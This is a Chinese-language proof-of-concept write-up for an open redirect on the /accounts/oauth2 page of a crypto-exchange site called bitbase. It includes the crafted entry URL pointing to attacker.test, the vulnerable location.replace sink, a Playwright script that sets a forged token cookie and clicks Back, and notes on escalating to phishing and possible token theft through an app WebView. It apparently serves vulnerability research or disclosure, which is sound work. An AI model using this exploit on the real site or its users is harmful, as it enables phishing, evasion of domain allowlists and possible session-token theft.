# bitbase /accounts/oauth2 Back 按钮 → location.replace(redirect_uri) 开放重定向

## 1. 前置条件
- 目标为 bitbase 前端 SPA 的任一入口（`https://www.bitbase.com`，同源码镜像域同型）。
- URL **必须同时带四个 query 参数**：`response_type`、`client_id`、`redirect_uri`、`scope`。
  缺任一 → 页面不解析 `redirect_uri`，Back 退化为 `history.back()`（`about:blank`）。
- 受害者浏览器中存在**任意** `token` cookie：已登录用户天然满足；实测伪造/过期值也能在页面挂载后
  约 1.5–3.5s 窗口内点击生效。无 cookie 时前端先跳 `/accounts/login`（原 query 保留），
  登录成功后按 sessionStorage 的 oauth2 标记回到本页。
- 受害者点击页面左上角 Back 箭头 **一次**。

## 2. 入口 URL
```
https://www.bitbase.com/accounts/oauth2?response_type=code&client_id=zzprobe&scope=read&redirect_uri=https%3A%2F%2Fattacker.test%2Fcb
```

## 3. 前端 sink（静态判据）
chunk `entries/src_modules_accounts_oauth2.m2f8Qoy-.js`：
```js
k = () => {
  if (x.redirect_uri && typeof window < "u") return location.replace(x.redirect_uri);
  /* ... */
  history.back();
}
```
无协议校验、无 host 白名单、无同源判断，直接 `location.replace`。

## 4. 动态复现（Playwright + 真实点击）
```python
#!/usr/bin/env python3
# pip install playwright && playwright install chromium
from playwright.sync_api import sync_playwright

HOST = "www.bitbase.com"
URL = ("https://www.bitbase.com/accounts/oauth2"
       "?response_type=code&client_id=zzprobe&scope=read"
       "&redirect_uri=https%3A%2F%2Fexample.com%2Foa12091")

with sync_playwright() as p:
    b = p.chromium.launch(headless=True)
    ctx = b.new_context()
    # 任意 token 值即可（伪造/过期也能在窗口期内触发）
    ctx.add_cookies([{"name": "token", "value": "zzprobe", "domain": HOST, "path": "/"}])
    pg = ctx.new_page()

    docs = []
    pg.on("request", lambda r: docs.append(r.url) if r.resource_type == "document" else None)

    pg.goto(URL, wait_until="load")
    pg.wait_for_timeout(2000)          # 等 SPA 挂载出 Back
    assert "Back" in pg.content()

    pg.click("text=Back")              # 左上角返回箭头（或 button:has-text("Back")）
    pg.wait_for_timeout(3000)

    print("final url:", pg.url)
    print("document requests:", docs)
    b.close()
```

## 5. 判据
- **成立**：出现 `document` 类型的请求指向 `https://example.com/oa12091`，且 `pg.url` 变为该外域、
  外域页面真实加载（非 `chrome-error://chromewebdata/`）。
- 目标域不可达时（如 `attacker.test`）CDP 仍能看到主文档发起 GET，只是最终落 `chrome-error://`，
  这同样证明跳转已发出。

## 6. 对照实验（排除假阳性）
| 变体 | 期望结果 | 说明 |
|---|---|---|
| `redirect_uri=https://www.bitbase.com/x` | final `/404`，无外域 document 请求 | 排除"统一 404/SPA 兜底" |
| 只带 `redirect_uri` 单参 | `about:blank` | 证明四参齐备是触发条件 |
| 不带 token cookie | 跳 `/accounts/login`，query 保留 | 说明对未登录用户需一次登录 |

## 7. 影响与升级
- 受信交易所域 → 任意外域的跳转/投递入口，可做钓鱼落地、绕过邮件/IM 里的域名白名单。
- 若受害者经 App 内置 WebView 打开该链接（其 `onLoadStop` 会向任意 https 页注入真实 token），
  可进一步升级为 token 外泄——该 WebView 行为需在实际 App 上另行确认，勿直接当已验证结论使用。

## 8. 失败常见原因
1. 参数不全（最常踩）。
2. 没有 `token` cookie 且未登录 → 被前端路由到登录页。
3. 点击时机不对：过早（Back 未渲染）或过晚（会话被踢、页面已跳）。
4. 只用 `curl` 看响应：sink 在 JS 里，curl 只能确认 200 与 "Back" 文案，永远看不到跳转。